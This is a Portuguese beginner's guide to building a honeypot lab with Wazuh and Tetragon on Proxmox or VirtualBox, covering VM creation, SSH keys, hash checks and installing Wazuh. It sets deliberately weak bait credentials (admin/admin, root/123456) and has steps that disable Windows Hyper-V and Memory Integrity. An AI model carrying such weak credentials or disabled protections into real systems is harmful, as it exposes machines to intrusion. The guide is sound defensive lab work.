# Guia de instalação do zero

Do computador vazio ao laboratório validado, no **Proxmox** ou no **VirtualBox**. Escrito para quem **nunca usou** máquina virtual, terminal Linux, SSH, Docker nem Wazuh. Se uma palavra for nova, veja o [`docs/GLOSSARIO.md`](docs/GLOSSARIO.md). Se algo der errado, veja o [`docs/PROBLEMAS.md`](docs/PROBLEMAS.md).

> **Versão 2 (03/12/2026).** Executada do começo ao fim no **Proxmox** em 02 e 03/12/2026 (resultados em [`docs/RELATORIO_EXPERIMENTOS.md`](docs/RELATORIO_EXPERIMENTOS.md)). A parte do **VirtualBox ainda não foi executada**. Os passos marcados com **[a confirmar]** ainda não foram conferidos nesta forma. Os tempos são estimativas, salvo onde está escrito "medido".

## Como ler este guia

1. Faça **só uma** das partes iniciais: a **0A** (Proxmox) **ou** a **0B** (VirtualBox).
2. Depois, siga as **Fases 1 a 8**, que valem para as duas. Onde a plataforma muda o passo, há um quadro:

> **No Proxmox:** … 
> **No VirtualBox:** …

Faça só a linha da sua plataforma.

Cada passo traz:
- **O quê e por quê:** uma ou duas frases.
- **Onde:** em que máquina o comando roda:

| Rótulo | Onde | Como chegar lá |
|---|---|---|
| **[WIN]** | o seu Windows, no **PowerShell** (não use Git Bash nem MSYS2) | menu Iniciar → digite `PowerShell` → "Windows PowerShell" |
| **[PVE]** | o Proxmox (só na Parte 0A) | [WIN] `ssh "root@$PVE_IP"` |
| **[101]** | a VM 101 (honeypot) | [WIN] `ssh -p $P101 "$ADMIN_L1@$H101"` e depois `sudo -i` (Fase 3) |
| **[102]** | a VM 102 (Wazuh) | [WIN] `ssh -p $P102 "$ADMIN_102@$H102"`. **Sem `sudo -i`:** os blocos [102] já usam `sudo` onde precisa e procuram os arquivos em `~`, a pasta do `ADMIN_102` |
| **[ATK]** | o atacante | Proxmox: [PVE] `pct start 103 2>/dev/null; pct enter 103`. VirtualBox: ligue a VM `atacante` e [WIN] `ssh -p $P103 "$ADMIN_103@$H103"` |

- **Comando:** caixa cinza; copie **a caixa inteira** e cole na janela certa (no PowerShell e no terminal Linux, colar é **botão direito** ou **Ctrl+V**). Pode ser repetido sem estragar nada.
- **Deve aparecer:** a saída esperada.
- **Se aparecer outra coisa:** o erro provável e a correção.

**Antes de colar um bloco, confira o prompt (o começo da linha onde se digita):**

| Prompt | Máquina |
|---|---|
| `PS C:\…>` | Windows |
| `root@pve:…#` | Proxmox |
| `<usuário>@wazuh:~$` (nunca `root@wazuh`) | VM 102 |
| `<usuário>@EBPF:~$` (ou `root@EBPF:~#` depois do `sudo -i`) | VM 101 |
| `root@atacante:~#` (Proxmox) ou `<usuário>@atacante:~$` (VirtualBox) | atacante |

Para sair de uma máquina e voltar à anterior, digite `exit`. Colar um bloco na janela errada é o erro mais comum (PROBLEMAS, P15).

**Os blocos [WIN] começam sempre com a mesma linha**, que lê o `lab.env` e prepara as variáveis (`$H101`, `$P101`…). Ela pode ser repetida; não apague essa linha.

### Tempo estimado

| Fase | O quê | Proxmox | VirtualBox |
|---|---|---|---|
| 0A / 0B | Plataforma | 60 min (instalar o Proxmox) | 45 min (Hyper-V, VirtualBox, rede) |
| 1 | Preparação (chave SSH, `lab.env`, arquivos de base) | 25 min | 30 min (download das ISOs) |
| 2 | VM 102: Wazuh | 50 min (25 esperando o instalador) | 70 min (+ instalar o Ubuntu) |
| 3 | VM 101: Ubuntu, kernel, Docker, Sysbox | 60 min | 60 min |
| 4 | Tetragon e isca | 15 min | 15 min |
| 5 | Regras do Wazuh e agente | 15 min | 15 min |
| 6 | Atacante | 15 min | 35 min (+ instalar o Ubuntu) |
| 7 | Resposta (escalada, webhook, corte) | 40 min | 40 min |
| 8 | Validação e "ouro" | 30 min | 30 min |
| | **Total** | **~5 h** | **~5 h 40** |

Dá para parar no fim de qualquer fase e continuar outro dia.

### Senhas e o `sudo`

- Você vai criar senhas para: o **root do Proxmox** (só 0A), os **administradores das VMs** e o **admin do Wazuh** (gerada pelo instalador). Guarde-as num **gerenciador de senhas** (cofre). **Nunca as escreva em arquivo** desta pasta.
- **`sudo`** executa um comando como administrador (root) e pede a senha do seu usuário. **Ao digitar a senha, nada aparece na tela, nem asteriscos.** É normal: digite e tecle Enter.
- `sudo -i` abre um "terminal de root": o prompt termina em `#`. Para sair, `exit`.
- As únicas credenciais escritas nesta pasta são as da **isca**: `admin/admin` e `root/123456`. Elas são **fracas de propósito**, para o atacante entrar. **Nunca as reaproveite em nada real.**

### Snapshot: como voltar atrás

Um **snapshot** é uma "foto" da máquina num instante. No fim de cada fase você tira um. Se algo der errado depois, volta para ele. O rollback **apaga** tudo o que foi feito na máquina depois do snapshot.

> **No Proxmox:** tirar: [PVE] `qm snapshot 101 NOME` (VMs 101 e 102) ou `pct snapshot 103 NOME` (atacante). Voltar: interface → a máquina → **Snapshots** → o snapshot → **Rollback**.
> **No VirtualBox:** tirar: [WIN] `& $VBM snapshot EBPF take NOME` (VMs `EBPF`, `wazuh` e `atacante`). Voltar: desligue a VM; no VirtualBox, clique na VM → ícone de lista ao lado do nome → **Snapshots** → o snapshot → **Restore**.

---

## Parte 0A. Proxmox

Faça esta parte **ou** a 0B.

### 0A.1 Requisitos

- **Um computador para o Proxmox** (ele vira um servidor dedicado; **o disco é apagado** na instalação), com:
  - CPU de 64 bits com virtualização **ligada na BIOS/UEFI**: procure "Intel VT-x" / "Intel Virtualization Technology" ou "AMD-V" / "SVM Mode" e deixe em **Enabled**;
  - **8 GB de RAM** no mínimo (o lab usa ~6,5 GB);
  - **disco de 128 GB** ou mais;
  - **cabo de rede** ligado ao roteador da sua casa (o Wi-Fi não serve para o Proxmox).
- **O seu Windows 10 ou 11**, na mesma rede, com este repositório na **Área de Trabalho**, numa pasta chamada `Honeypot-Lab-Local` (passo 1.2).
- **Internet** nas duas máquinas.

### 0A.2 Instalar o Proxmox VE 9.2

Siga a documentação oficial: <https://pve.proxmox.com/pve-docs/chapter-pve-installation.html>. Resumo:
1. Baixe a ISO "Proxmox VE 9.2" em <https://www.proxmox.com/en/downloads> e grave-a num pendrive com o **Rufus** ou o **balenaEtcher**.
2. Dê boot pelo pendrive no computador do Proxmox e escolha **Install Proxmox VE (Graphical)**.
3. Aceite a licença; em **Target Harddisk**, escolha o disco (ele será apagado).
4. País, fuso e teclado: os seus.
5. **Senha de root** (guarde no cofre) e um e-mail qualquer.
6. **Management Network:** a placa de rede com cabo; **Hostname** `pve.lab`; **IP Address**: um IP livre da sua rede (ex.: `192.168.0.20/24`), com o **Gateway** da sua casa e **DNS** `1.1.1.1` (passo 0A.4 mostra como descobrir o gateway). Anote esse IP: é o `PVE_IP`.
7. **Install**. No fim, tire o pendrive e reinicie.

**Deve aparecer** na tela do Proxmox: `Please use your web browser to configure this server - connect to: https://<IP>:8006/`.

### 0A.3 Abrir a interface web

No navegador do Windows: `https://PVE_IP:8006` (o IP do passo anterior).
- Aviso de "conexão não particular": é o certificado próprio do Proxmox. Clique em **Avançado** → **Continuar**.
- Login: usuário `root`, a senha do passo 0A.2, Realm **Linux PAM standard authentication**.
- A janela "No valid subscription" é normal no uso gratuito: clique em **OK**.

À esquerda aparece **Datacenter** → o seu servidor (ex.: `pve`).

### 0A.4 Escolher os IPs do lab

**O quê e por quê:** no Proxmox, as máquinas ficam na rede da sua casa. Elas precisam de três endereços fixos que nenhum outro aparelho use.

1. Descubra a sua rede:
   ```powershell
   # [WIN]
   ipconfig | Select-String "IPv4|Máscara|Mask|Gateway"
   ```
   **Deve aparecer**, por exemplo: `Endereço IPv4: 192.168.0.15`, `Máscara de Sub-rede: 255.255.255.0` e `Gateway Padrão: 192.168.0.1`. A máscara `255.255.255.0` corresponde a `MASK=24`.
2. Escolha três IPs da mesma rede, **fora da faixa que o roteador distribui** (DHCP). Na dúvida, use números altos, como `.201`, `.202` e `.203`.
3. Teste se cada um está livre:
   ```powershell
   # [WIN] (troque pelos IPs escolhidos)
   Test-Connection -Count 2 -Quiet 192.168.0.201; Test-Connection -Count 2 -Quiet 192.168.0.202; Test-Connection -Count 2 -Quiet 192.168.0.203
   ```
   **Deve aparecer** `False` três vezes. `True` quer dizer que algum aparelho já usa aquele IP: escolha outro.
4. Anote: `PVE_IP`, o gateway, a máscara e os três IPs. Eles vão para o `lab.env` na Fase 1.

**Atenção:** no Proxmox, a isca fica **visível para toda a rede de casa**. Use só numa rede sua.

Siga para a **Fase 1**.

---

## Parte 0B. VirtualBox

Faça esta parte **ou** a 0A. Ela vale para um computador Windows 10 ou 11 (por exemplo, o do laboratório da faculdade).

### 0B.1 Requisitos

| Item | Precisa | Como conferir |
|---|---|---|
| Memória | **16 GB** ou mais (o lab usa 9 GB: VM 101 3 GB, VM 102 5 GB, atacante 1 GB) | Gerenciador de Tarefas → Desempenho → Memória |
| Disco livre | **80 GB** (ISOs ~6 GB, discos das VMs ~45 GB ocupados, snapshots) | Explorador de Arquivos → Este Computador |
| Virtualização na BIOS | **VT-x** (Intel) ou **AMD-V/SVM** (AMD) ligada | Gerenciador de Tarefas → Desempenho → CPU → **Virtualização: Habilitado** |
| Administrador | direito de administrador no Windows (para instalar o VirtualBox e desligar o Hyper-V) | ao instalar, o Windows pede a confirmação de administrador |
| Hyper-V, Plataforma de Máquina Virtual, WSL2 e Integridade de memória | **desligados** (passo 0B.2) | passo 0B.2 |
| Internet | durante a instalação | — |
| VirtualBox | **7.1 ou mais novo** **[a confirmar a versão exata usada]** | Ajuda → Sobre o VirtualBox |

Se "Virtualização" aparecer **Desabilitado**, ela precisa ser ligada na BIOS/UEFI (no laboratório, peça ao técnico).

### 0B.2 Desligar o Hyper-V, o WSL2 e a Integridade de memória

**Por quê:** quando o Windows usa o próprio hipervisor (Hyper-V), o VirtualBox roda por cima dele, bem mais devagar, e o eBPF do Tetragon pode se comportar diferente. Este passo **reinicia o computador**.

1. Confira:
   ```powershell
   # [WIN]
   (Get-CimInstance Win32_ComputerSystem).HypervisorPresent
   ```
   - `False`: o Hyper-V já está desligado. Pule para o 0B.3.
   - `True`: siga os itens 2 a 4.
2. Abra um **PowerShell como administrador** (menu Iniciar → digite `PowerShell` → botão direito → **Executar como administrador**) e rode:
   ```powershell
   # [WIN] (PowerShell de ADMINISTRADOR)
   bcdedit /set hypervisorlaunchtype off
   foreach ($r in 'Microsoft-Hyper-V-All','VirtualMachinePlatform','HypervisorPlatform','Microsoft-Windows-Subsystem-Linux') { try { Disable-WindowsOptionalFeature -Online -NoRestart -FeatureName $r -ErrorAction Stop | Out-Null; "desligado: $r" } catch { "nao instalado: $r" } }
   ```
   **Deve aparecer** `A operação foi concluída com êxito` e uma linha para cada recurso. Isso também desliga o WSL2.
3. **Integridade de memória:** Segurança do Windows → **Segurança do dispositivo** → **Detalhes do isolamento de núcleo** → **Integridade de memória: Desativado**. Se estiver cinza (bloqueado pela organização), peça ao técnico.
4. **Reinicie** o computador e repita o item 1: deve aparecer `False`.

### 0B.3 Instalar o VirtualBox

1. Baixe o instalador para Windows ("Windows hosts") em <https://www.virtualbox.org/wiki/Downloads>.
2. Instale com as opções padrão. Ele avisa que a rede cai por um instante: é normal.
3. Abra o VirtualBox. **Deve aparecer** a janela principal, ainda sem máquinas.

### 0B.4 Rede NAT do lab

**O quê e por quê:** uma **Rede NAT** do VirtualBox (`HoneypotNAT`, `10.0.50.0/24`) liga as três VMs entre si e à internet, **sem expô-las à rede da faculdade**. Do seu computador, você chega a elas por **portas redirecionadas** em `127.0.0.1` (só o próprio computador alcança).

| Porta no seu computador | Leva a | Para quê |
|---|---|---|
| `127.0.0.1:2201` | VM 101 (`10.0.50.21`), porta 22 | SSH da VM 101 |
| `127.0.0.1:2202` | VM 102 (`10.0.50.22`), porta 22 | SSH da VM 102 |
| `127.0.0.1:2203` | atacante (`10.0.50.23`), porta 22 | SSH do atacante |
| `127.0.0.1:8443` | VM 102 (`10.0.50.22`), porta 443 | painel do Wazuh |

A isca (portas 2222 e 2375 da VM 101) **não** tem redirecionamento: só o atacante, de dentro da Rede NAT, a alcança.

```powershell
# [WIN]
$VBM = Join-Path $env:ProgramFiles 'Oracle\VirtualBox\VBoxManage.exe'
& $VBM natnetwork list | Select-String 'HoneypotNAT' -Quiet
if (-not (& $VBM natnetwork list | Select-String 'HoneypotNAT' -Quiet)) { & $VBM natnetwork add --netname HoneypotNAT --network "10.0.50.0/24" --enable --dhcp off }
foreach ($r in 'ssh101:tcp:[127.0.0.1]:2201:[10.0.50.21]:22','ssh102:tcp:[127.0.0.1]:2202:[10.0.50.22]:22','ssh103:tcp:[127.0.0.1]:2203:[10.0.50.23]:22','painel:tcp:[127.0.0.1]:8443:[10.0.50.22]:443') { & $VBM natnetwork modify --netname HoneypotNAT --port-forward-4 $r 2>$null }
& $VBM natnetwork list
```

**Deve aparecer** na lista: `Name: HoneypotNAT`, `Network: 10.0.50.0/24`, `Gateway: 10.0.50.1`, `DHCP Server: No` e as quatro regras de "Port-forwarding". **[a confirmar]** o texto exato da listagem. Na interface, a rede aparece em **Arquivo → Ferramentas → Gerenciador de Rede → Redes NAT**.

- Se a rede da faculdade já usar `10.0.50.x`, troque o terceiro número (ex.: `10.0.60.0/24`) **em todo este passo** e nos IPs do `lab.env`.

Os valores do `lab.env` (Fase 1) no VirtualBox são **sempre** estes: `PLATAFORMA=virtualbox`, `PVE_IP=nenhum`, `GW=10.0.50.1`, `DNS=1.1.1.1`, `MASK=24`, `IP_101=10.0.50.21`, `IP_102=10.0.50.22`, `IP_103=10.0.50.23`.

Siga para a **Fase 1**.

---

## Fase 1. Preparação

### 1.1 PowerShell e chave SSH

**O quê e por quê:** o SSH abre um terminal de outra máquina dentro do seu Windows. A **chave SSH** é um par de arquivos que substitui a senha: a parte pública vai para as máquinas, e a privada nunca sai do seu PC.

```powershell
# [WIN] no PowerShell do Windows: o prompt comeca com "PS C:\".
ssh -V
if (-not (Test-Path "$HOME\.ssh\id_ed25519")) { ssh-keygen -t ed25519 -f "$HOME\.ssh\id_ed25519" }
Get-Content "$HOME\.ssh\id_ed25519.pub"
```

- O `ssh-keygen` pergunta duas vezes por uma *passphrase* (senha da chave): pode deixar vazio, teclando Enter.
- **Deve aparecer:** `OpenSSH_for_Windows_…` e uma linha começando por `ssh-ed25519 AAAA…`.
- **Se aparecer** `ssh : O termo 'ssh' não é reconhecido`: instale o cliente OpenSSH (Configurações → Sistema → Recursos opcionais → Adicionar → "Cliente OpenSSH") e abra outro PowerShell.

### 1.2 A pasta e a linha de carga

**O quê:** o repositório deve estar na **Área de Trabalho**, numa pasta chamada `Honeypot-Lab-Local`. Baixe-o de um destes jeitos:

- **Com o Git** (o Git para Windows vem de git-scm.com):
  ```powershell
  # [WIN]
  git clone https://github.com/rafael-msz/tetragon-lab.git (Join-Path ([Environment]::GetFolderPath('Desktop')) 'Honeypot-Lab-Local')
  ```
- **Sem o Git:** no GitHub, **Code → Download ZIP**. Extraia na Área de Trabalho e renomeie a pasta `tetragon-lab-main` para `Honeypot-Lab-Local`.

O repositório já vem com os fins de linha do Linux (LF), por causa do `.gitattributes`. Não salve os arquivos do `kit` num editor do Windows que troque isso: o `sha256sum -c` do 1.4 acusa.

Todo bloco [WIN] começa com esta linha, que lê o `kit\lab.env`:

```powershell
# [WIN]
$PASTA = Join-Path ([Environment]::GetFolderPath('Desktop')) 'Honeypot-Lab-Local'; . ([scriptblock]::Create((Get-Content -Raw "$PASTA\scripts\carrega-lab.ps1")))
```

- **Deve aparecer:** `lab.env: plataforma=EDITE_AQUI …` (antes de preencher o arquivo, os valores aparecem como `EDITE_AQUI`).
- **Se aparecer `NAO ACHEI …`:** a pasta não está na Área de Trabalho. Nesse caso, em **todos** os blocos [WIN], troque o começo da linha por `$PASTA = 'C:\caminho\da\pasta\Honeypot-Lab-Local';`.

### 1.3 Preencher o `lab.env`

```powershell
# [WIN]
$PASTA = Join-Path ([Environment]::GetFolderPath('Desktop')) 'Honeypot-Lab-Local'; . ([scriptblock]::Create((Get-Content -Raw "$PASTA\scripts\carrega-lab.ps1")))
notepad "$PASTA\kit\lab.env"
```

Troque **cada** `EDITE_AQUI`:

> **No Proxmox:** `PLATAFORMA=proxmox`, `PVE_IP`, `GW`, `MASK` e os três IPs do passo 0A.4. `ADMIN_103=root`.
> **No VirtualBox:** os valores do fim do passo 0B.4 (`PLATAFORMA=virtualbox`, `PVE_IP=nenhum`, `GW=10.0.50.1`, `IP_101=10.0.50.21`…). Em `ADMIN_103`, o usuário que você vai criar na VM atacante (ex.: `atkadmin`).

- Nas duas: `DNS=1.1.1.1` (muitos roteadores não respondem ao DNS de máquinas com IP fixo; PROBLEMAS, P17).
- Nomes de usuário (`ADMIN_L1`, `ADMIN_102`, `ADMIN_103`): só letras minúsculas. Para a VM 102, **não use `wazuh`**.
- Não mexa nas linhas `STORAGE`, `MIRROR`, `PORTA_…` e `CORTE_POLITICA`.
- Salve com **Ctrl+S** e feche. Rode de novo a linha de carga: **deve aparecer** a sua plataforma e os seus endereços, sem `EDITE_AQUI`.

### 1.4 Arquivos de base e hashes

**O quê e por quê:** baixar o instalador do Ubuntu e as outras bases, e conferir a **impressão digital (SHA256)** de cada uma. Se ela bater, o arquivo é idêntico ao usado no lab validado.

#### No Proxmox

Autorize a chave no Proxmox e copie o kit para ele:

```powershell
# [WIN] (1a vez: responda "yes" a impressao digital e digite a senha de root do Proxmox)
$PASTA = Join-Path ([Environment]::GetFolderPath('Desktop')) 'Honeypot-Lab-Local'; . ([scriptblock]::Create((Get-Content -Raw "$PASTA\scripts\carrega-lab.ps1")))
$k = (Get-Content "$HOME\.ssh\id_ed25519.pub").Trim()
ssh "root@$PVE_IP" "grep -qxF '$k' ~/.ssh/authorized_keys || echo '$k' >> ~/.ssh/authorized_keys; echo '$k' > /root/chave-notebook.pub"
ssh -o BatchMode=yes "root@$PVE_IP" pveversion
ssh "root@$PVE_IP" 'rm -rf /root/kit'
scp -r "$PASTA\kit" "root@${PVE_IP}:/root/"
```

- Na primeira conexão aparece `Are you sure you want to continue connecting (yes/no/[fingerprint])?`. Digite `yes` e tecle Enter.
- **Deve aparecer:** `pve-manager/9.2.x/...` **sem pedir senha**, e a cópia dos arquivos. **Se pedir a senha no `pveversion`,** repita o bloco.

Entre no Proxmox (`ssh "root@$PVE_IP"`) e rode:

```bash
# [PVE] confere o kit, arruma o lab.env e baixa as bases (~3,6 GB na 1a vez)
cd /root/kit && sed -i 's/\r$//' lab.env
sha256sum -c --quiet MANIFEST.sha256 && echo KIT_OK
grep -n '^[^#]*EDITE_AQUI' lab.env || echo LAB_ENV_PREENCHIDO
. /root/kit/lab.env
pvesm set $STORAGE --content images,vztmpl,import,rootdir,iso,backup && grep content /etc/pve/storage.cfg
cd /var/lib/vz/template/iso
[ -f ubuntu-26.04-live-server-amd64.iso ] || curl -fLO https://releases.ubuntu.com/26.04/ubuntu-26.04-live-server-amd64.iso || curl -fLO https://old-releases.ubuntu.com/releases/26.04/ubuntu-26.04-live-server-amd64.iso
[ -f noble-server-cloudimg-amd64.img ] || curl -fLO https://cloud-images.ubuntu.com/noble/20261017/noble-server-cloudimg-amd64.img
sha256sum ubuntu-26.04-live-server-amd64.iso noble-server-cloudimg-amd64.img
pveam update >/dev/null; pveam list $STORAGE | grep -q debian-12-standard_12.12-1 || pveam download $STORAGE debian-12-standard_12.12-1_amd64.tar.zst
sha256sum /var/lib/vz/template/cache/debian-12-standard_12.12-1_amd64.tar.zst
```

**Deve aparecer:** `KIT_OK`, `LAB_ENV_PREENCHIDO`, a linha `content` com `rootdir`, e estes hashes:

| Arquivo | SHA256 |
|---|---|
| `ubuntu-26.04-live-server-amd64.iso` | `dec49008a71f6098d0bcfc822021f4d042d5f2db279e4d75bdd981304f1ca5d9` |
| `noble-server-cloudimg-amd64.img` | `04e8f2461a16a44e78a370284471f29616cdd9baf1893df25807b71f985b6c94` |
| `debian-12-standard_12.12-1_amd64.tar.zst` | `ff5c55cba730fc1e93bc7de3e0ea4aecb05c692094009cfcf2999973a56f15e5` |

- **Se aparecer `FAILED`** no `sha256sum -c`: um arquivo do kit foi alterado (ou ganhou fins de linha do Windows); baixe o repositório de novo (passo 1.2).
- **Se um hash for diferente:** apague o arquivo (`rm <arquivo>`) e rode o bloco de novo. Se continuar diferente, veja o P4.

Digite `exit` para voltar ao PowerShell.

#### No VirtualBox

Baixe as duas ISOs na pasta Downloads e confira os hashes (~6 GB):

```powershell
# [WIN]
$PASTA = Join-Path ([Environment]::GetFolderPath('Desktop')) 'Honeypot-Lab-Local'; . ([scriptblock]::Create((Get-Content -Raw "$PASTA\scripts\carrega-lab.ps1")))
$D = Join-Path $env:USERPROFILE 'Downloads'
$I26 = "$D\ubuntu-26.04-live-server-amd64.iso"
if (-not (Test-Path $I26)) { curl.exe -fL -o $I26 https://releases.ubuntu.com/26.04/ubuntu-26.04-live-server-amd64.iso; if (-not $?) { curl.exe -fL -o $I26 https://old-releases.ubuntu.com/releases/26.04/ubuntu-26.04-live-server-amd64.iso } }
$h26 = (Get-FileHash $I26).Hash.ToLower(); "26.04: " + ($(if ($h26 -eq 'dec49008a71f6098d0bcfc822021f4d042d5f2db279e4d75bdd981304f1ca5d9') {'HASH_OK'} else {"HASH_DIFERENTE $h26"}))
$s = (curl.exe -fsL https://releases.ubuntu.com/24.04/SHA256SUMS) | Select-String 'live-server-amd64\.iso' | Select-Object -First 1
$h24, $n24 = $s.Line -split ' \*'; $I24 = "$D\$n24"
if (-not (Test-Path $I24)) { curl.exe -fL -o $I24 "https://releases.ubuntu.com/24.04/$n24" }
"24.04 ($n24): " + ($(if ((Get-FileHash $I24).Hash.ToLower() -eq $h24) {'HASH_OK'} else {'HASH_DIFERENTE'}))
```

**Deve aparecer:** `26.04: HASH_OK` e `24.04 (ubuntu-24.04.x-live-server-amd64.iso): HASH_OK`. O hash da 24.04 é conferido contra a lista oficial (`SHA256SUMS`) do site do Ubuntu, porque a versão "x" muda com o tempo.

- **Se aparecer `HASH_DIFERENTE`:** apague o arquivo da pasta Downloads e rode o bloco de novo. Se continuar, veja o P4.

**Aceite da Fase 1:** `KIT_OK`, `LAB_ENV_PREENCHIDO` e os hashes certos (Proxmox), ou os dois `HASH_OK` (VirtualBox).

---

## Fase 2. VM 102: Wazuh (50 a 70 min)

**O quê e por quê:** o Wazuh recebe os eventos da VM 101, aplica as regras e mostra os alertas.

### 2.1 Criar a VM

#### No Proxmox

A VM nasce de uma imagem pronta do Ubuntu 24.04 (*cloud image*), já com IP e com a sua chave. Ela não aceita login por senha.

```bash
# [PVE]
. /root/kit/lab.env
qm status 102 >/dev/null 2>&1 && echo "A VM 102 JA EXISTE: pule este bloco" || {
qm create 102 --name wazuh --memory 4096 --cores 2 --cpu x86-64-v2-AES --ostype l26 \
  --scsihw virtio-scsi-single --net0 virtio,bridge=vmbr0 --agent 0 --onboot 0 --serial0 socket --vga serial0
qm set 102 --scsi0 $STORAGE:0,import-from=/var/lib/vz/template/iso/noble-server-cloudimg-amd64.img,format=qcow2,iothread=1,discard=on | tail -1
qm resize 102 scsi0 40G
qm set 102 --ide2 $STORAGE:cloudinit --boot order=scsi0
qm set 102 --ciuser $ADMIN_102 --sshkeys /root/chave-notebook.pub --ipconfig0 ip=$IP_102/$MASK,gw=$GW --nameserver "$DNS" --ciupgrade 0
qm start 102; }
qm config 102 | grep nameserver
```

**Deve aparecer:** `scsi0: successfully created disk…`, nenhuma linha com `error` e `nameserver: 1.1.1.1`. A VM começa com 4 GB de RAM, que o instalador do Wazuh exige; no fim da fase ela desce para 3,5 GB. Espere **2 minutos** (primeiro boot) e digite `exit`.

#### No VirtualBox

1. No VirtualBox, **Máquina → Novo** (ou **Novo**). Preencha **[a confirmar]** os nomes exatos dos campos na sua versão:

| Campo | Valor |
|---|---|
| Nome | `wazuh` (exatamente assim: os snapshots usam esse nome) |
| Imagem ISO | `Downloads\ubuntu-24.04.x-live-server-amd64.iso` |
| Tipo / Versão | `Linux` / `Ubuntu (64-bit)` |
| Pular a instalação desassistida ("Skip Unattended Installation") | **marcado** |
| Memória base | `5120` MB |
| Processadores | `2` |
| EFI | desmarcado |
| Disco rígido virtual | criar agora, **50 GB**, sem pré-alocar |

2. **Finalizar**. Com a VM `wazuh` selecionada: **Configurações → Rede → Adaptador 1**: "Conectado a" **Rede NAT**, "Nome" **HoneypotNAT** → **OK**.
3. **Iniciar**. Instale o Ubuntu 24.04 seguindo o [Anexo: o instalador do Ubuntu, tela a tela](#anexo-o-instalador-do-ubuntu-tela-a-tela), coluna **VM 102**.
4. Depois do reboot, a janela da VM mostra `wazuh login:`. Pode minimizá-la.

### 2.2 Primeiro acesso e cópia dos arquivos

**Atenção, troca de máquina:** este bloco roda no **Windows**. Digite `exit` até o prompt voltar a `PS C:\…>`.

```powershell
# [WIN] no PowerShell do Windows: o prompt comeca com "PS C:\".
$PASTA = Join-Path ([Environment]::GetFolderPath('Desktop')) 'Honeypot-Lab-Local'; . ([scriptblock]::Create((Get-Content -Raw "$PASTA\scripts\carrega-lab.ps1")))
$k = (Get-Content "$HOME\.ssh\id_ed25519.pub").Trim()
ssh -p $P102 "$ADMIN_102@$H102" "mkdir -p ~/.ssh && chmod 700 ~/.ssh && (grep -qxF '$k' ~/.ssh/authorized_keys 2>/dev/null || echo '$k' >> ~/.ssh/authorized_keys) && chmod 600 ~/.ssh/authorized_keys"
ssh -o BatchMode=yes -p $P102 "$ADMIN_102@$H102" 'hostname; lsb_release -ds'
scp -P $P102 -r "$PASTA\kit\vm102" "$PASTA\kit\lab.env" "$PASTA\scripts" "${ADMIN_102}@${H102}:"
ssh -p $P102 "$ADMIN_102@$H102" "ls -d vm102 scripts lab.env; ls vm102/sbin/hp-canal-webhook"
```

- Responda `yes` à impressão digital. No VirtualBox, a 1ª linha `ssh` pede a senha do `ADMIN_102` (no Proxmox, não pede).
- **Deve aparecer:** `wazuh` e `Ubuntu 24.04.x LTS` **sem pedir senha** na 2ª linha `ssh`; depois, a cópia dos arquivos e os nomes `vm102`, `scripts`, `lab.env` e `vm102/sbin/hp-canal-webhook` (este só existe nesta versão da pasta).
- **Se a VM já recebeu uma cópia de outra versão da pasta,** antes do `scp` renomeie as pastas antigas: [102] `cd ~ && for d in vm102 scripts; do [ -d $d ] && mv $d $d-antigo-$(date +%H%M); done`.
- **Se aparecer `Connection refused` ou `timed out`:** espere mais 1 minuto e repita.
- **Se aparecer `Permission denied (publickey)`** (Proxmox): a chave não entrou na VM. Veja o P8.
- **Se aparecer `REMOTE HOST IDENTIFICATION HAS CHANGED`:** veja o P7.

### 2.3 Instalar o Wazuh (o passo demorado)

**O quê e por quê:** o instalador oficial, **na versão fixa 4.14.10, que vem no kit**. O endereço público do instalador já instala a 4.14.11.

```bash
# [102]  (entre com: ssh -p $P102 "$ADMIN_102@$H102")
sed -i 's/\r$//' ~/lab.env && . ~/lab.env
getent hosts packages.wazuh.com >/dev/null && echo DNS_OK || echo "SEM DNS: pare aqui e veja docs/PROBLEMAS.md, P17"
sudo systemctl stop apt-daily.timer apt-daily-upgrade.timer unattended-upgrades 2>/dev/null
sudo sed -i -E "s#http://(archive|security)\.ubuntu\.com/ubuntu/?#$MIRROR/#" /etc/apt/sources.list.d/ubuntu.sources
cp ~/vm102/wazuh-install.sh-4.14.10 ~/wazuh-install.sh
echo "db5f8d37703b3673ec0e6b30834499756cbd093d828fc24d7f5b276980ea1bf6  /home/$USER/wazuh-install.sh" | sha256sum -c
grep -m1 'readonly wazuh_version' ~/wazuh-install.sh
systemctl is-active -q hp-wazuh-install 2>/dev/null || [ -f /var/ossec/bin/wazuh-control ] || \
  { getent hosts packages.wazuh.com >/dev/null && sudo systemd-run --unit=hp-wazuh-install --collect -p WorkingDirectory=$HOME bash wazuh-install.sh -a; }
sudo journalctl -u hp-wazuh-install -f -o cat
```

- No VirtualBox, o primeiro `sudo` pede a senha do `ADMIN_102`.
- **Deve aparecer:** `DNS_OK`, `wazuh-install.sh: OK`, `readonly wazuh_version="4.14.10"` e, em seguida, o andamento da instalação.
- **Atenção: demora uns 25 minutos.** Mesmo que feche a janela, a instalação continua; para voltar a acompanhar, rode só a última linha.
- **Pode ignorar:** várias linhas `tr: write error: Broken pipe` (vêm da geração das senhas) e avisos como "The home directory ... already exists". Não são erros.
- **O fim esperado** é `INFO: Installation finished.`, com um resumo e a senha do usuário `admin`. Tecle **Ctrl+C** para sair do acompanhamento.
- **Se terminar com `ERROR: Could not load the changes.`**, veja o **P1**.

### 2.4 Ajustes depois da instalação

```bash
# [102]
[ -d /etc/wazuh-indexer/backup ] && sudo mv /etc/wazuh-indexer/backup /root/wazuh-indexer-backup-$(date +%Y%m%d)
sudo apt-mark hold wazuh-manager wazuh-indexer wazuh-dashboard filebeat
sudo systemctl start apt-daily.timer apt-daily-upgrade.timer
sudo tar -O -xf ~/wazuh-install-files.tar wazuh-install-files/wazuh-passwords.txt | grep -A1 "'admin'"
[ -f ~/wazuh-install-files.tar ] && sudo mv ~/wazuh-install-files.tar /root/ && sudo chmod 600 /root/wazuh-install-files.tar
```

- 1ª linha: tira de dentro da configuração um diretório que impediria o banco de dados (*indexer*) de subir no próximo boot (P2).
- 2ª linha: impede que um `apt upgrade` leve o Wazuh para a 4.14.11.
- 4ª linha: mostra a senha do `admin`. **Copie-a para o seu cofre.**
- 5ª linha: guarda o pacote do instalador (tem as senhas) só em `/root`.

### 2.5 Memória final

> **No Proxmox:** digite `exit` e, no Proxmox: [PVE] `qm shutdown 102 --timeout 300 && qm set 102 --memory 3584 && qm start 102`
> **No VirtualBox:** nada a fazer (a VM fica com 5 GB).

### 2.6 Aceite da Fase 2

Espere **3 minutos** depois do boot.

```bash
# [102]
systemctl is-active wazuh-manager wazuh-indexer wazuh-dashboard filebeat
sudo filebeat test output | tail -2
